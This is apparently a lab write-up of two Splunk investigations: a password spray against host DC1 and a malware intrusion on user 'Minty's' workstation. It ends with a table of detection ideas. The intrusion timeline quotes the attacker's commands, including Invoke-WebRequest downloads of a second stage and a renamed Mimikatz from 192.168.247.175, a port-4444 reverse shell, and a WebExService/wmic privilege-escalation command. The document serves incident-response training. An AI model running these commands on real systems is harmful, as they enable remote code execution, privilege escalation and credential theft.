# Investigations

Two cases investigated with SPL on a cloned Controller. The log exports are not part of this repo (see `.gitignore`).

| Part | Case |
|------|------|
| 1 | Password spray (brute force) |
| 2 | Malware intrusion on a workstation |
| 3 | Detection ideas |

---

## Part 1 - Password spray

**Data:** Windows Security events exported to CSV and uploaded with `index=summary`, `host=windows_event`, `source=spray.csv`, `sourcetype=csv` ([screenshot 12](../screenshots/12-spray-upload-success.png)).

```
source="spray.csv" host="windows_event" index="summary" sourcetype="csv"
```

Result: **4,234 events** ([screenshot 13](../screenshots/13-spray-events.png)). The events are Windows Security-Auditing records on host `DC1`, for example logoff (4634) and special logon (4672).

### Failed logons - event 4625

```
source="spray.csv" host="windows_event" index="summary" sourcetype="csv" "Event ID"=4625 | timechart span=10s dc(_raw) by source
```

[Screenshot 14](../screenshots/14-event-4625-timechart.png): **2,386 events**, a steady 345 to 367 per 10 seconds between 17:51:40 and 17:52:50 on 2019-11-19 (the first and last buckets are partial: 209 and 55).

### Explicit-credential logons - event 4648

```
source="spray.csv" host="windows_event" index="summary" sourcetype="csv" "Event ID"=4648 | timechart span=10s dc(_raw) by source
```

[Screenshot 15](../screenshots/15-event-4648-timechart.png): **2,387 events**, about 310 per 10 seconds over the same window.

### What it shows

- A **flat, high rate** (30 to 35 attempts a second) over about 70 seconds is automated, not a person mistyping.
- A burst of 4625 (failed logon) with matching 4648 (logon attempted with explicit credentials) from one machine is the pattern of a **password spray or brute force** against many accounts.
- A good next step is to count by account and source address to see whether one password is tried against many users (spray) or many passwords against one user (brute force):

```
source="spray.csv" index="summary" "Event ID"=4625 | stats count by Account_Name, Source_Network_Address
```

(field names depend on how the CSV columns were extracted; adjust to your data)

### Note on the counts

4,234 events in total, but 2,386 + 2,387 is more than that. The text search `"Event ID"=4625` is matching more than the event-ID field alone, so some events are counted under both searches. Extract the event ID as a field and count with `stats count by EventCode` to get an exact split.

---

## Part 2 - Malware intrusion (user "Minty")

**Data:** Sysmon-style process-creation and network events exported to CSV, uploaded to `index=main`, `sourcetype=csv`.

### Questions answered

| # | Question | Answer | Screenshot |
|---|----------|--------|------------|
| 1 | File downloaded through Firefox | `cookie_recipe.exe` (in `C:\Users\minty\Downloads`) | [23](../screenshots/23-minty-download-file.png) |
| 2 | First connection (IP:port) | `192.168.247.175:4444` at 2019-11-19 00:24:04 (event ID 3) | [24](../screenshots/24-minty-attacker-commands.png) |
| 3 | First attacker command | `whoami` at 2019-11-19 00:24:15 | [24](../screenshots/24-minty-attacker-commands.png) |
| 4 | Service used for privilege escalation | `webexservice` | [25](../screenshots/25-minty-privilege-escalation.png) |
| 5 | Credential-dumping binary | `C:\cookie.exe` (Mimikatz, renamed) | [26](../screenshots/26-minty-credential-dumping.png) |

### Timeline (2019-11-19)

| Time | Event |
|------|-------|
| earlier | Minty clicks a recipe link in Firefox and downloads `cookie_recipe.exe` |
| 00:24:04 | The payload connects out to `192.168.247.175:4444` (reverse shell) |
| 00:24:15 | `whoami` |
| 00:24:45 | `ls` |
| 00:25:40 | `ls C:\` |
| 00:25:50 | `sc query type= service` (list services) |
| 00:28:32 | `Invoke-WebRequest -Uri http://192.168.247.175/cookie_recipe2.exe -OutFile cookie_recipe2.exe` (second stage) |
| 00:31:55 | `sc start webexservice a software-update 1 wmic process call create "cmd.exe /c C:\Users\minty\Downloads\cookie_recipe2.exe"` |
| 00:32:47 | `whoami` again, now running as SYSTEM through `C:\WebExService.exe` |
| 00:35:25 | Downloads `mimikatz_trunk.zip` from GitHub |
| 00:41:02 | `Invoke-WebRequest http://192.168.247.175/mimikatz.exe -OutFile C:\cookie.exe` |
| 00:41:47 | `mimilib.dll` saved to `C:\mimilib.dll` |

### How the attack worked

1. **Initial access (user execution):** the user ran a downloaded executable that looked like a recipe.
2. **Command and control:** the executable opened an outbound connection to port 4444, a common reverse-shell port, so the attacker had a shell as Minty.
3. **Discovery:** `whoami`, `ls` and `sc query` to learn the user, files and services.
4. **Privilege escalation:** the attacker started the vulnerable `webexservice` service with arguments that make it run an arbitrary command as SYSTEM, using it to launch the second stage.
5. **Credential access:** Mimikatz, renamed to `cookie.exe` to blend in, can dump logon credentials from memory (MITRE ATT&CK T1003, OS Credential Dumping).

### Searches

All in [../queries/malware-investigation.spl](../queries/malware-investigation.spl):

```
source="Minty_download_malicious_activity.csv" host="localhost.localdomain" index="main" sourcetype="csv" firefox cookie
source="Minty_download_malicious_activity.csv" host="Minty" index="main" sourcetype="csv" cookie_recipe.exe | table _time CommandLine EventID gl2_remote_ip gl2_remote_port ParentProcessCommandLine ParentProcessImage
source="Minty_download_malicious_activity.csv" host="Minty" index="main" sourcetype="csv" cookie_recipe2.exe | table _time CommandLine EventID ParentProcessCommandLine ParentProcessImage
```

The parent process `cookie_recipe.exe` on every command links the whole session to the single download.

---

## Part 3 - Detection ideas

| Signal | Why |
|--------|-----|
| Executable launched from `Downloads` that then makes an outbound connection | Initial payload calling home |
| Outbound traffic to port 4444 | Default Metasploit/reverse-shell port |
| `cmd.exe /c` children of a user-downloaded file running `whoami`, `sc query` | Hands-on-keyboard discovery |
| `sc start <service> ... wmic process call create` | Service abuse for SYSTEM execution |
| `Invoke-WebRequest` to a bare IP | Tool download |
| Process named after something harmless that loads `sekurlsa`/`mimilib` | Credential dumping |
| 4625 bursts over 30 events per second from one source | Spray or brute force |
